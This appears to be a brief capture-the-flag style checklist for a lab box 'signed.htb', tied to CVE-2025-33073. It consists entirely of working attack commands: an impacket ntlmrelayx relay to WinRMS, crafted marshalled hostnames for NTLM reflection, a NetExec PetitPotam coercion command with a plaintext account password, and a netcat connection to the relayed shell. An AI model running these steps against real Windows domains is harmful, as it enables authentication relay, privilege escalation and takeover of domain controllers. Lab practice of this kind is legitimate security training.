- Case - 1
	- [ ] CVE-2025-33073
	- [ ] `impacket-ntlmrelayx -t winrms://240.0.0.1 -smb2support -debug`
	```
	localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA
	dc011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA
	signed1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA
	```
	- [ ] `nxc smb DC01.signed.htb -u mssqlsvc -p 'purPLE9795!@' -M coerce_plus -o L=localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA M=Petit`
	- [ ] `nc 127.0.0.1 11000`